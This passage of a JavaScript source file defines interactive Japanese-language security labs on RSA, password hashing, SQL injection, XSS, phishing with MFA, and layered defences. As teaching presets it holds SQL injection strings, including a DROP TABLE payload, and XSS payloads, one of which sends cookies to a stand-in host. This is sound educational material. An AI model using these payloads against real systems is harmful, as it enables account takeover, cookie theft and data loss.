/* Security track — hands-on live labs. Engine: LL.renderLab in assets/js/player.js.
 * Everything runs locally in the page: nothing typed here is sent anywhere, and the XSS
 * lab only inspects markup in an inert parser — it never executes it. */
window.LL_LABS = window.LL_LABS || {};
(function () {
  'use strict';
  var LABS = window.LL_LABS;

  /* ---- tiny local drawing kit ---- */
  function kit(L) {
    var K = {};
    K.T = function (x, y, s, o) {
      o = o || {};
      var st = 'font-size:' + (o.fs || 15) + 'px;' + (o.c ? 'fill:' + o.c + ';' : '') + (o.w ? 'font-weight:' + o.w + ';' : '') + (o.mono ? 'font-family:var(--mono);' : '');
      var e = L.svg('text', { x: x, y: y, 'text-anchor': o.a || 'start', 'dominant-baseline': o.b || 'auto', style: st }, o.p || K.p);
      e.textContent = s; return e;
    };
    K.R = function (x, y, w, h, o) {
      o = o || {};
      return L.svg('rect', { x: x, y: y, width: Math.max(0, w), height: Math.max(0, h), rx: o.rx == null ? 8 : o.rx,
        style: 'fill:' + (o.f || 'var(--surface)') + ';stroke:' + (o.s || 'var(--line-strong)') + ';stroke-width:' + (o.sw == null ? 1.5 : o.sw) + ';' + (o.fo != null ? 'fill-opacity:' + o.fo + ';' : '') }, o.p || K.p);
    };
    K.Ln = function (x1, y1, x2, y2, o) {
      o = o || {};
      return L.svg('line', { x1: x1, y1: y1, x2: x2, y2: y2, style: 'stroke:' + (o.s || 'var(--line-strong)') + ';stroke-width:' + (o.sw || 2) + ';' + (o.d ? 'stroke-dasharray:' + o.d + ';' : '') + (o.op != null ? 'opacity:' + o.op : '') }, o.p || K.p);
    };
    K.C = function (cx, cy, r, o) {
      o = o || {};
      return L.svg('circle', { cx: cx, cy: cy, r: r, style: 'fill:' + (o.f || L.color('blue')) + ';stroke:' + (o.s || 'var(--surface)') + ';stroke-width:' + (o.sw == null ? 2 : o.sw) }, o.p || K.p);
    };
    K.P = function (d, o) {
      o = o || {};
      return L.svg('path', { d: d, style: 'fill:' + (o.f || 'none') + ';stroke:' + (o.s || L.color('blue')) + ';stroke-width:' + (o.sw || 2.5) + ';stroke-linejoin:round;' + (o.d ? 'stroke-dasharray:' + o.d + ';' : '') + (o.fo != null ? 'fill-opacity:' + o.fo : '') }, o.p || K.p);
    };
    K.G = function (p) { return L.svg('g', {}, p); };
    return K;
  }
  var red = '#D3261F', blue = '#3B7DD8', amber = '#E8962E', purple = '#9B5FC0', teal = '#0FA38F', green = '#2E9E4F';
  var MUTED = 'var(--muted)';
  /* a text field in the control panel (redraws on every keystroke) */
  function textIn(L, label, value) {
    var w = document.createElement('label'); w.className = 'lab-f';
    w.innerHTML = '<span class="lab-l"><span>' + label + '</span></span><input class="lb-in" spellcheck="false" autocomplete="off">';
    L.panel.appendChild(w);
    var i = w.querySelector('input'); i.value = value; i.setAttribute('aria-label', label);
    i.addEventListener('input', L.update);
    return i;
  }
  var esc = function (t) { return String(t).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;'); };
  var sm = function (t) { return '<span class="lb-sm">' + t + '</span>'; };
  var chunk = function (s, n) { var out = []; for (var i = 0; i < s.length; i += n) out.push(s.slice(i, i + n)); return out.length ? out : ['']; };
  var modpow = function (b, e, m) { b = BigInt(b); e = BigInt(e); m = BigInt(m); var r = 1n; b %= m; while (e > 0n) { if (e & 1n) r = r * b % m; b = b * b % m; e >>= 1n; } return Number(r); };
  var egcdInv = function (a, m) { var m0 = m, x0 = 0, x1 = 1; if (m === 1) return 0; while (a > 1) { var q = Math.floor(a / m), t = m; m = a % m; a = t; t = x0; x0 = x1 - q * x0; x1 = t; } return x1 < 0 ? x1 + m0 : x1; };
  var gcd = function (a, b) { while (b) { var t = b; b = a % b; a = t; } return a; };
  var fmtTime = function (s) {
    if (!isFinite(s)) return '永遠';
    if (s < 1) return '一瞬';
    var u = [[31557600e9, '十億年'], [31557600e6, '百万年'], [31557600, '年'], [86400, '日'], [3600, '時間'], [60, '分'], [1, '秒']];
    for (var i = 0; i < u.length; i++) if (s >= u[i][0]) { var v = s / u[i][0]; return (v >= 100 ? Math.round(v).toLocaleString() : v.toFixed(1)) + ' ' + u[i][1]; }
    return s.toFixed(1) + ' 秒';
  };

  /* ======================= Encryption: key counts + toy RSA ======================= */
  LABS['encryption'] = {
    title: '鍵の数を数え、おもちゃの RSA 鍵ペアで暗号化してみよう',
    goal: '人数を増やして、共通鍵がなぜ拡張しにくいのかを確認します。そのあと素数とメッセージを選び、RSA を手計算で実行します。',
    h: 340,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var ppl = L.slider({ label: '内密に通信したい人数', min: 2, max: 14, value: 6 });
      var P = [11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47, 53, 59, 61];
      var pS = L.select({ label: '素数 p', options: [[17, '17'], [23, '23'], [31, '31'], [61, '61']], value: 61 });
      var qS = L.select({ label: '素数 q', options: [[19, '19'], [29, '29'], [43, '43'], [53, '53']], value: 53 });
      var msg = L.slider({ label: 'メッセージ m（数値）', min: 2, max: 999, value: 65 });
      var oSym = L.out('必要な共通鍵の数'), oAsym = L.out('必要な鍵ペアの数'), oC = L.out('暗号文 c'), oD = L.out('復号結果');
      void P;
      L.on(function () {
        g.innerHTML = '';
        var n = ppl.value, R = 110, cx = 170, cy = 175;
        var pts = []; for (var i = 0; i < n; i++) { var a = -Math.PI / 2 + i / n * 2 * Math.PI; pts.push([cx + R * Math.cos(a), cy + R * Math.sin(a)]); }
        for (var i2 = 0; i2 < n; i2++) for (var j = i2 + 1; j < n; j++) K.Ln(pts[i2][0], pts[i2][1], pts[j][0], pts[j][1], { s: amber, sw: 1.6, op: 0.75 });
        pts.forEach(function (p) { K.C(p[0], p[1], 11, { f: blue }); });
        K.T(cx, 28, '共通鍵：ペアごとに秘密が1つ', { a: 'middle', fs: 15, w: 800 });
        K.T(cx, 322, n + ' 人 → ' + (n * (n - 1) / 2) + ' 個の共有鍵', { a: 'middle', fs: 15, w: 700, c: amber });
        /* RSA */
        var p = +pS.value, q = +qS.value, N = p * q, phi = (p - 1) * (q - 1), e = 17;
        while (gcd(e, phi) !== 1) e += 2;
        var d = egcdInv(e, phi), m = Math.min(msg.value, N - 1), c = modpow(m, e, N), back = modpow(c, d, N);
        var x = 380;
        K.R(x, 14, 400, 316, { f: 'var(--surface)', s: 'var(--line-strong)' });
        K.T(x + 20, 42, '公開鍵：おもちゃの RSA', { fs: 15, w: 800 });
        var rows = [
          ['n = p × q', p + ' × ' + q + ' = ' + N, 'var(--text)'],
          ['φ = (p−1)(q−1)', String(phi), 'var(--text)'],
          ['公開鍵 (e, n)', '(' + e + ', ' + N + ')', teal],
          ['秘密鍵 d', d + '   (e·d ≡ 1 mod φ)', red],
          ['暗号化 c = mᵉ mod n', m + '^' + e + ' mod ' + N + ' = ' + c, blue],
          ['復号 m = cᵈ mod n', c + '^' + d + ' mod ' + N + ' = ' + back, back === m ? green : red]
        ];
        rows.forEach(function (r, k) {
          K.T(x + 20, 80 + k * 42, r[0], { fs: 14, c: MUTED });
          K.T(x + 20, 99 + k * 42, r[1], { fs: 15, w: 700, mono: 1, c: r[2] });
        });
        oSym.set(n * (n - 1) / 2, n > 6 ? 'bad' : ''); oAsym.set(n, 'good'); oC.set(c); oD.set(back, back === m ? 'good' : 'bad');
        L.say('共有鍵は <b>n(n−1)/2</b> で増えます（' + (n * (n - 1) / 2) + ' 個、' + n + ' 人で）。鍵ペアは <b>n</b> で増えます。誰でも (' + e + ', ' + N + ') で暗号化できますが、<b>d = ' + d + '</b> だけが復号できます。実際の鍵には約 300 桁の素数を使います。' + (msg.value >= N ? ' （m は n 未満に制限しました。）' : ''));
      });
    }
  };

  /* ======================= Password hashing ======================= */
  LABS['password-hashing'] = {
    title: 'パスワードをハッシュ化し、GPU 攻撃にどれだけ耐えられるか見積もろう',
    goal: 'パスワードを入力し、ハッシュを選んで bcrypt のコストを動かします。ソルトをオフにすると、その重要性がわかります。',
    h: 330,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var pw = textIn(L, 'パスワード（ブラウザー内にとどまります）', 'sunshine2024');
      var alg = L.select({ label: 'ハッシュ関数', options: [['md5', 'MD5'], ['sha', 'SHA-256'], ['bcrypt', 'bcrypt']], value: 'sha' });
      var cost = L.slider({ label: 'bcrypt のコスト係数', min: 4, max: 16, value: 12, fmt: function (v) { return v + ' (2^' + v + ')'; } });
      var salt = L.check({ label: 'ユーザーごとに固有のソルト', value: true });
      var oSpace = L.out('必要な推測回数'), oRate = L.out('GPU の推測回数 / 秒'), oTime = L.out('解読までの時間'), oLen = L.out('長さ · 文字種');
      var COMMON = ['123456', 'password', '12345678', 'qwerty', '123456789', '12345', 'iloveyou', '111111', 'abc123', 'sunshine', 'letmein', 'monkey', 'dragon', 'football', 'admin', 'welcome'];
      var hashes = { a: '', b: '' }, ver = 0;
      function hex(buf) { return Array.prototype.map.call(new Uint8Array(buf), function (x) { return ('0' + x.toString(16)).slice(-2); }).join(''); }
      function digest(s) { return crypto.subtle ? crypto.subtle.digest('SHA-256', new TextEncoder().encode(s)).then(hex) : Promise.resolve('（HTTPS が必要）'); }
      L.on(function () {
        var v = pw.value, my = ++ver;
        /* real SHA-256 of salt + password for two users who chose the same password */
        Promise.all([digest((salt.value ? 'x9Qe' : '') + v), digest((salt.value ? 'Lm2b' : '') + v)]).then(function (h) {
          if (my !== ver) return; hashes.a = h[0]; hashes.b = h[1]; draw();
        });
        draw();
      });
      function draw() {
        g.innerHTML = '';
        var v = pw.value, cs = 0;
        if (/[a-z]/.test(v)) cs += 26; if (/[A-Z]/.test(v)) cs += 26; if (/\d/.test(v)) cs += 10; if (/[^a-zA-Z\d]/.test(v)) cs += 33;
        var base = v.toLowerCase().replace(/[\d!@#$%^&*._-]+$/, '');
        var dict = COMMON.indexOf(v.toLowerCase()) !== -1 || COMMON.indexOf(base) !== -1;
        var space = dict ? 1e6 : Math.pow(Math.max(cs, 1), v.length);
        var rate = alg.value === 'md5' ? 1.6e11 : alg.value === 'sha' ? 2.2e10 : 1.8e5 * Math.pow(2, 5 - cost.value);
        var secs = space / 2 / rate;
        K.T(30, 36, 'データベースに保存された値', { fs: 15, w: 800 });
        [['alice', hashes.a, salt.value ? 'x9Qe' : '—'], ['bob', hashes.b, salt.value ? 'Lm2b' : '—']].forEach(function (u, i) {
          var y = 62 + i * 70;
          K.R(30, y, 740, 58, { f: 'var(--surface)' });
          K.T(46, y + 24, u[0], { fs: 15, w: 800 });
          K.T(46, y + 46, 'salt ' + u[2], { fs: 14, mono: 1, c: MUTED });
          K.T(170, y + 24, alg.value === 'bcrypt' ? '$2b$' + cost.value + '$…' : alg.value === 'md5' ? 'md5:' : 'sha256:', { fs: 14, mono: 1, c: MUTED });
          K.T(170, y + 46, (u[1] || '…').slice(0, 64), { fs: 14, mono: 1, c: hashes.a && hashes.a === hashes.b ? red : blue });
        });
        K.T(30, 222, hashes.a && hashes.a === hashes.b ? '同じパスワードは同じハッシュになります。1つ解読すれば両方解読でき、レインボーテーブルも有効です。' : '同じパスワードでもソルトが違えば、ハッシュはまったく別物になります。', { fs: 15, w: 700, c: hashes.a === hashes.b ? red : green });
        /* time bar on a log scale: 1 s … 1e12 years */
        var lg = Math.log10(Math.max(secs, 1e-3)), mx = Math.log10(3.15e19), x0 = 30, W = 740;
        K.R(x0, 250, W, 26, { f: 'var(--surface-2)', s: 'none', rx: 13 });
        var frac = Math.max(0.02, Math.min(1, (lg + 3) / (mx + 3)));
        K.R(x0, 250, W * frac, 26, { f: frac < 0.3 ? red : frac < 0.55 ? amber : green, s: 'none', rx: 13 });
        [['1 s', 0], ['1 日', 4.94], ['1 年', 7.5], ['100万年', 13.5], ['1兆年', 19.5]].forEach(function (t) {
          var x = x0 + W * (t[1] + 3) / (mx + 3); K.T(Math.min(x, 760), 302, t[0], { a: 'middle', fs: 14, c: MUTED });
        });
        oSpace.set(sm(dict ? '辞書に載っている' : space < 1e15 ? Math.round(space).toLocaleString() : space.toExponential(1)), dict ? 'bad' : '');
        oRate.set(sm(rate >= 1e6 ? rate.toExponential(1) : Math.round(rate).toLocaleString()));
        oTime.set(sm(fmtTime(secs)), secs < 86400 * 30 ? 'bad' : secs < 3.15e9 ? 'warn' : 'good');
        oLen.set(v.length + ' · ' + cs);
        L.say(dict
          ? '<b>' + esc(v) + '</b> はよくあるパスワード（またはその変形）です。攻撃者はまず単語リストを試すので、ハッシュの速さはほとんど関係ありません。'
          : alg.value !== 'bcrypt'
            ? '高速なハッシュなら、GPU 1 台で毎秒 <b>' + rate.toExponential(1) + '</b> 回推測できます。<b>bcrypt</b> に切り替えて、コストを上げましょう。'
            : 'bcrypt のコストを +1 するごとに、1 回の推測にかかる処理が<b>2 倍</b>になります。あなたにはログインごとに 1 回、攻撃者には推測のたびにかかります。');
      }
    }
  };

  /* ======================= SQL injection: real mini SQL evaluator ======================= */
  LABS['sql-injection'] = {
    title: 'ログインフォームを攻撃し、プレースホルダーで修正しよう',
    goal: '攻撃ボタンを試すか、自分で入力してみましょう。そのあとパラメータ化クエリに切り替えます。',
    h: 340,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var mode = L.select({ label: 'クエリの書き方', options: [['concat', '文字列連結'], ['param', 'パラメータ化']], value: 'concat' });
      var user = textIn(L, 'ユーザー名', 'alice');
      var pass = textIn(L, 'パスワード', 'wrong');
      var USERS0 = [['alice', 'w0nderland', 'user'], ['bob', 'builder!', 'user'], ['admin', 'S3cret#', 'admin']];
      var users = USERS0.slice(), dropped = false;
      L.button("' OR '1'='1", function () { user.value = "x' OR '1'='1"; pass.value = "x' OR '1'='1"; L.update(); });
      L.button("admin'--", function () { user.value = "admin'--"; pass.value = 'anything'; L.update(); });
      L.button('DROP TABLE', function () { user.value = "x'; DROP TABLE users;--"; pass.value = ''; L.update(); });
      L.button('テーブルをリセット', function () { users = USERS0.slice(); dropped = false; user.value = 'alice'; pass.value = 'wrong'; L.update(); });
      var oRows = L.out('返された行数'), oLogin = L.out('ログインしたユーザー'), oStmt = L.out('実行されたステートメント');
      /* --- a tiny SQL subset: SELECT * FROM users WHERE <expr>; DROP TABLE users; comments -- --- */
      function lex(src) {
        var t = [], i = 0;
        while (i < src.length) {
          var ch = src[i];
          if (/\s/.test(ch)) { i++; continue; }
          if (ch === '-' && src[i + 1] === '-') break;              /* comment: ignore the rest */
          if (ch === "'") { var j = i + 1, s = ''; while (j < src.length && src[j] !== "'") s += src[j++]; if (j >= src.length) throw new Error('unterminated string'); t.push(['str', s]); i = j + 1; continue; }
          if (/[0-9]/.test(ch)) { var n = ''; while (/[0-9]/.test(src[i] || '')) n += src[i++]; t.push(['str', n]); continue; }
          if (/[A-Za-z_*]/.test(ch)) { var w = ''; while (/[A-Za-z_0-9*]/.test(src[i] || '')) w += src[i++]; t.push(['id', w]); continue; }
          if ('=();'.indexOf(ch) !== -1) { t.push(['op', ch]); i++; continue; }
          throw new Error('unexpected ' + ch);
        }
        return t;
      }
      function run(src) {
        var t = lex(src), k = 0, out = { rows: null, stmts: 0, dropped: false };
        var peek = function () { return t[k] || ['eof', '']; }, kw = function (w) { var p = peek(); return p[0] === 'id' && p[1].toUpperCase() === w; };
        var need = function (w) { if (!kw(w)) throw new Error('expected ' + w); k++; };
        function atom(row) {
          var p = t[k++] || ['eof'];
          if (p[0] === 'str') return p[1];
          if (p[0] === 'op' && p[1] === '(') { var v = or(row); k++; return v; }
          if (p[0] === 'id') { var col = { name: 0, pw: 1, role: 2 }[p[1].toLowerCase()]; if (col === undefined) throw new Error('no column ' + p[1]); return row[col]; }
          throw new Error('syntax error');
        }
        function cmp(row) { var a = atom(row); if (peek()[1] === '=') { k++; var b = atom(row); return String(a) === String(b); } return !!a; }
        function and(row) { var v = cmp(row); while (kw('AND')) { k++; var r = cmp(row); v = v && r; } return v; }
        function or(row) { var v = and(row); while (kw('OR')) { k++; var r = and(row); v = v || r; } return v; }
        while (k < t.length) {
          if (peek()[1] === ';') { k++; continue; }
          if (kw('SELECT')) {
            k++; k++; need('FROM'); need('USERS');
            if (dropped) throw new Error('table users does not exist');
            need('WHERE');
            var start = k, rows = [];
            users.forEach(function (r) { k = start; if (or(r)) rows.push(r); });
            if (users.length === 0) or(['', '', '']);
            out.rows = rows; out.stmts++;
          } else if (kw('DROP')) { k++; need('TABLE'); k++; out.dropped = true; out.stmts++; }
          else throw new Error('syntax error near ' + peek()[1]);
        }
        return out;
      }
      L.on(function () {
        g.innerHTML = '';
        var u = user.value, p = pass.value, res, err = null, sqlText;
        if (mode.value === 'concat') {
          sqlText = "SELECT * FROM users WHERE name = '" + u + "' AND pw = '" + p + "'";
          try { res = run(sqlText); if (res.dropped) { dropped = true; users = []; } } catch (e) { err = e.message; }
        } else {
          sqlText = 'SELECT * FROM users WHERE name = ? AND pw = ?';
          res = dropped ? null : { rows: users.filter(function (r) { return r[0] === u && r[1] === p; }), stmts: 1 };
          if (dropped) err = 'table users does not exist';
        }
        K.T(24, 34, mode.value === 'concat' ? 'データベースが受け取る SQL：' : 'SQL は固定され、値は別に渡されます：', { fs: 15, w: 800 });
        K.R(24, 46, 752, mode.value === 'concat' ? 88 : 100, { f: '#141a2e', s: 'none' });
        var lines = chunk(sqlText, 68);
        var tail = sqlText.indexOf("'" + u + "'") !== -1 ? sqlText.indexOf(u) : -1;
        lines.slice(0, 3).forEach(function (ln, i) { K.T(40, 72 + i * 22, ln, { fs: 14, mono: 1, c: '#e9eefc' }); });
        if (mode.value === 'param') {
          K.T(40, 116, 'bind ?1 = ' + JSON.stringify(u), { fs: 14, mono: 1, c: '#7fd6c4' });
          K.T(40, 136, 'bind ?2 = ' + JSON.stringify(p), { fs: 14, mono: 1, c: '#7fd6c4' });
        }
        void tail;
        var injected = mode.value === 'concat' && /['\-;]/.test(u + p);
        if (injected) K.T(24, 160, '⚠ 入力に引用符やコメント文字が含まれ、クエリを書き換えています', { fs: 14, w: 700, c: red });
        /* table */
        var ty = 180;
        K.T(24, ty + 10, dropped ? 'テーブル users：削除済み' : 'users テーブル', { fs: 15, w: 800, c: dropped ? red : 'var(--text)' });
        USERS0.forEach(function (r, i) {
          var hit = res && res.rows && res.rows.some(function (x) { return x[0] === r[0]; });
          var y = ty + 24 + i * 34;
          K.R(24, y, 400, 28, { f: hit ? amber : 'var(--surface)', fo: hit ? 0.3 : 1, s: dropped ? red : 'var(--line-strong)', rx: 6 });
          K.T(36, y + 19, r[0], { fs: 14, mono: 1, w: 700, c: dropped ? MUTED : 'var(--text)' }); K.T(150, y + 19, r[1], { fs: 14, mono: 1, c: MUTED }); K.T(300, y + 19, r[2], { fs: 14, mono: 1, c: MUTED });
        });
        var rows = res && res.rows ? res.rows.length : 0, who = rows ? res.rows[0][0] : null;
        var inj = mode.value === 'concat' && /'/.test(u + p), bad = who && inj;
        K.R(450, ty + 24, 326, 96, { f: who ? (bad ? red : green) : 'var(--surface-2)', fo: who ? 0.15 : 1, s: who ? (bad ? red : green) : 'var(--line-strong)' });
        K.T(613, ty + 62, err ? 'エラー' : bad ? 'ログイン突破！' : who ? 'ログイン成功' : 'ログイン失敗', { a: 'middle', fs: 18, w: 800, c: err ? red : who ? (bad ? red : green) : MUTED });
        K.T(613, ty + 88, err ? err.slice(0, 34) : who ? 'ログイン: ' + who : '一致する行なし', { a: 'middle', fs: 14, c: MUTED });
        oRows.set(err ? '–' : rows); oLogin.set(who || '–', bad ? 'bad' : who ? 'good' : ''); oStmt.set(err ? 'error' : res.stmts, res && res.stmts > 1 ? 'bad' : '');
        L.say(mode.value === 'param'
          ? 'プレースホルダーを使うと、入力は<b>常にただのデータ</b>です。<code>' + esc(u.slice(0, 30)) + '</code> はそのままの名前として比較されるので、この細工ではユーザーが見つかりません。'
          : dropped ? '入力が SELECT を終わらせ、<b>2 つ目の文</b>を実行しました。テーブルは消えました。<b>テーブルをリセット</b>を押してください。'
            : bad ? 'インジェクション成功！引用符が文字列を閉じ、入力が<b>SQL コード</b>になりました。あなたはパスワードなしで <b>' + who + '</b> としてログインしています。'
              : '通常の入力：クエリは意図どおりに動きます。次に攻撃ボタンを試してみましょう。');
      });
    }
  };

  /* ======================= XSS: inspect what the page would do ======================= */
  LABS['xss'] = {
    title: 'コメントを投稿して、他の訪問者のブラウザーで何が実行されるか見てみよう',
    goal: 'コメントを入力するか、攻撃ボタンを使います。出力エンコードと Content-Security-Policy を切り替えてみましょう。ここでは何も実際には実行されません。',
    h: 330,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var txt = textIn(L, 'コメント', 'いい記事！<b>ありがとう</b>');
      var enc = L.check({ label: '出力をエンコード（HTML エスケープ）', value: false });
      var csp = L.check({ label: "CSP: script-src 'self'", value: false });
      L.button('&lt;script&gt;', function () { txt.value = '<script>fetch("//evil.test?c="+document.cookie)</script>'; L.update(); });
      L.button('img onerror', function () { txt.value = '<img src=x onerror="alert(document.cookie)">'; L.update(); });
      L.button('javascript: リンク', function () { txt.value = '<a href="javascript:steal()">win a prize</a>'; L.update(); });
      var oHtml = L.out('作成された要素'), oRun = L.out('スクリプトが実行される'), oCookie = L.out('Cookie の露出');
      var escH = function (s) { return s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;'); };
      L.on(function () {
        g.innerHTML = '';
        var raw = txt.value, out = enc.value ? escH(raw) : raw;
        /* inert parse: DOMParser never runs scripts or handlers */
        var doc = new DOMParser().parseFromString('<body>' + out + '</body>', 'text/html');
        var els = doc.body.querySelectorAll('*'), threats = [];
        els.forEach(function (e) {
          if (e.tagName === 'SCRIPT') threats.push(['インライン <script>', 'inline']);
          Array.prototype.forEach.call(e.attributes, function (a) {
            if (/^on/i.test(a.name)) threats.push(['イベントハンドラ ' + a.name, 'inline']);
            if (/^(href|src|action)$/i.test(a.name) && /^\s*javascript:/i.test(a.value)) threats.push(['javascript: URL', 'inline']);
          });
        });
        var runs = threats.length > 0 && !csp.value;
        K.T(24, 34, 'サーバーがすべての訪問者に送る HTML：', { fs: 15, w: 800 });
        K.R(24, 46, 752, 76, { f: '#141a2e', s: 'none' });
        chunk(out, 70).slice(0, 3).forEach(function (ln, i) { K.T(40, 72 + i * 21, ln, { fs: 14, mono: 1, c: '#e9eefc' }); });
        K.T(24, 154, 'ブラウザーがそこから構築するもの：', { fs: 15, w: 800 });
        K.R(24, 166, 752, 70, { f: 'var(--surface)' });
        var tags = Array.prototype.map.call(els, function (e) { return '<' + e.tagName.toLowerCase() + '>'; });
        K.T(40, 194, els.length ? tags.slice(0, 6).join('  ') + (tags.length > 6 ? ' …' : '') : 'プレーンテキストのみ · 要素なし', { fs: 15, mono: 1, w: 700, c: els.length ? blue : green });
        K.T(40, 220, 'テキスト： ' + (doc.body.textContent || '').slice(0, 60), { fs: 14, c: MUTED });
        var col = !threats.length ? green : runs ? red : amber;
        K.R(24, 252, 752, 62, { f: col, fo: 0.13, s: col });
        K.T(40, 280, !threats.length ? '安全：実行可能なものはページに届きませんでした。' : runs ? 'XSS: ' + threats[0][0] + ' が全訪問者のブラウザーで実行されます。' : 'CSP がブロック： ' + threats[0][0] + ' は拒否されました。', { fs: 16, w: 800, c: col });
        K.T(40, 302, !threats.length ? (enc.value ? 'エンコードで < > が &lt; &gt; に変わり、テキストとして表示され、タグとしては解析されません。' : '無害なマークアップだけです。') : runs ? 'Cookie の読み取り、ユーザーへのなりすまし、ページの書き換えが可能です。' : '多層防御です。ただし本当の対策は、やはり出力のエンコードです。', { fs: 14, c: MUTED });
        oHtml.set(els.length); oRun.set(threats.length ? (runs ? 'はい' : 'ブロック') : 'いいえ', runs ? 'bad' : threats.length ? 'warn' : 'good');
        oCookie.set(runs && /cookie/i.test(raw) ? 'はい' : 'いいえ', runs && /cookie/i.test(raw) ? 'bad' : 'good');
        L.say(enc.value ? '<b>出力のエンコード</b>により、ブラウザーはコメントをテキストとして表示します。<code>&amp;lt;script&amp;gt;</code> は描画されるだけで、実行されません。'
          : threats.length ? 'ユーザーのテキストが <b>HTML</b> になってしまいました。<b>出力をエンコード</b>をオンにしましょう。対策はデータが HTML と出会う場所で行います。'
            : '生の HTML がそのまま受け入れられます。今は無害ですが、攻撃ボタンを試してみましょう。');
      });
    }
  };

  /* ======================= Authentication: phishing vs MFA ======================= */
  LABS['authentication'] = {
    title: '200人のユーザーをフィッシングして、第2要素ごとの防御効果を見よう',
    goal: 'フィッシングの成功率、第2要素、トークンの有効期間を変えてみましょう。',
    h: 330,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var phish = L.slider({ label: '偽ページにパスワードを入力するユーザー', min: 0, max: 60, value: 20, fmt: function (v) { return v + '%'; } });
      var mfa = L.select({ label: '第2要素', options: [['none', 'なし'], ['sms', 'SMS コード'], ['totp', 'アプリのコード'], ['key', 'パスキー']], value: 'none' });
      var life = L.slider({ label: 'セッショントークンの有効期間', min: 5, max: 1440, step: 5, value: 60, fmt: function (v) { return v >= 60 ? (v / 60).toFixed(v % 60 ? 1 : 0) + ' h' : v + ' 分'; } });
      var oPw = L.out('盗まれたパスワード'), oIn = L.out('乗っ取られたアカウント'), oWin = L.out('盗まれたトークンの悪用可能期間'), oRate = L.out('乗っ取り率');
      /* share of phished users whose 2nd factor the attacker also captures (real-time relay / SIM swap) */
      var BYPASS = { none: 1, sms: 0.4, totp: 0.25, key: 0 };
      L.on(function () {
        g.innerHTML = '';
        var rnd = L.rand(42), N = 200, stolen = 0, taken = 0;
        K.T(24, 30, '200人（点1つが1人）', { fs: 15, w: 800 });
        for (var i = 0; i < N; i++) {
          var r1 = rnd(), r2 = rnd(), col = '#8A7A70', st = 'safe';
          if (r1 * 100 < phish.value) { stolen++; st = 'pw'; col = amber; if (r2 < BYPASS[mfa.value]) { taken++; st = 'own'; col = red; } }
          var cx = 40 + (i % 25) * 22, cy = 56 + Math.floor(i / 25) * 22;
          K.C(cx, cy, 9, { f: col, sw: 1.5 }); void st;
        }
        [['だまされなかった', '#8A7A70'], ['パスワードは盗まれたが MFA が防いだ', amber], ['アカウント乗っ取り', red]].forEach(function (l, i) {
          K.C(40, 248 + i * 24, 8, { f: l[1], sw: 1 }); K.T(56, 253 + i * 24, l[0], { fs: 14 });
        });
        /* token window bar */
        var x0 = 600, h = Math.min(1, life.value / 1440) * 200;
        K.T(680, 40, 'トークンは有効なまま', { a: 'middle', fs: 14, w: 700 });
        K.R(650, 56, 60, 200, { f: 'var(--surface-2)', s: 'var(--line-strong)' });
        K.R(650, 256 - h, 60, h, { f: life.value > 240 ? red : life.value > 60 ? amber : green, s: 'none', rx: 6 });
        K.T(680, 280, life.value >= 60 ? (life.value / 60).toFixed(1) + ' h' : life.value + ' 分', { a: 'middle', fs: 15, w: 800 });
        K.T(680, 300, 'トークンが漏れた場合', { a: 'middle', fs: 14, c: MUTED });
        void x0;
        oPw.set(stolen, stolen ? 'warn' : 'good'); oIn.set(taken, taken ? 'bad' : 'good');
        oWin.set(life.value >= 60 ? (life.value / 60).toFixed(1) + ' h' : life.value + ' 分', life.value > 240 ? 'bad' : '');
        oRate.set((taken / N * 100).toFixed(1) + '%');
        L.say(mfa.value === 'none' ? '第 2 要素がないと、<b>盗まれたパスワードはすべて盗まれたアカウント</b>になります（' + taken + ' / 200）。'
          : mfa.value === 'key' ? '<b>パスキー</b>は本物のサイトに結び付いているので、偽ページには中継できるものがありません。漏えいしたパスワードは ' + stolen + ' 件ですが、乗っ取られたアカウントは 0 です。'
            : 'コードは役立ちますが、偽ページはそれをリアルタイムで<b>中継</b>できます。それでも ' + taken + ' 件のアカウントが乗っ取られました。トークンの有効期間を短くすれば、漏えいの被害を抑えられます。');
      });
    }
  };

  /* ======================= Zero trust: layered defences ======================= */
  LABS['zero-trust'] = {
    title: '防御を重ねて、300回の攻撃を仕掛けよう',
    goal: '層のオンとオフを切り替え、それぞれの性能を設定します。攻撃が穴をすり抜けていく様子を見てみましょう。',
    h: 330,
    build: function (L) {
      var K = kit(L), g = K.G(), dots = K.G(); K.p = g;
      var LAY = [['ファイアウォール', 60, blue], ['MFA', 70, purple], ['最小権限', 50, teal], ['セグメンテーション', 50, amber], ['EDR', 60, green]];
      var on = LAY.map(function (l, i) { return L.check({ label: l[0] + ' (' + l[1] + '% 検知）', value: i < 2 }); });
      var q = L.slider({ label: '各層の性能', min: 0.5, max: 1.3, step: 0.05, value: 1, fmt: function (v) { return '×' + v.toFixed(2); } });
      var oB = L.out('侵害の確率'), oN = L.out('侵害数 / 300'), oL = L.out('有効な層');
      var XS = [180, 300, 420, 540, 660], atk = [], seed = 3;
      L.button('もう一度攻撃', function () { seed++; L.update(); }, { primary: true });
      function caught(l) { return Math.min(0.99, LAY[l][1] / 100 * q.value); }
      L.on(function () {
        g.innerHTML = ''; dots.innerHTML = '';
        K.T(40, 32, '攻撃者', { fs: 15, w: 800, c: red, p: g }); K.T(760, 32, 'データ', { a: 'end', fs: 15, w: 800, c: green, p: g });
        LAY.forEach(function (l, i) {
          var act = on[i].value;
          K.R(XS[i] - 9, 48, 18, 250, { f: act ? l[2] : 'var(--line)', fo: act ? 0.55 : 0.5, s: 'none', rx: 6, p: g });
          K.T(XS[i], 320, l[0].split(' ')[0], { a: 'middle', fs: 14, w: 700, c: act ? 'var(--text)' : MUTED, p: g });
        });
        K.R(735, 140, 40, 60, { f: green, fo: 0.25, s: green, p: g });
        var rnd = L.rand(seed), breaches = 0, pAll = 1;
        LAY.forEach(function (l, i) { if (on[i].value) pAll *= 1 - caught(i); });
        atk = [];
        for (var a = 0; a < 300; a++) {
          var stop = 9;
          for (var i = 0; i < 5; i++) if (on[i].value && rnd() < caught(i)) { stop = i; break; }
          if (stop === 9) breaches++;
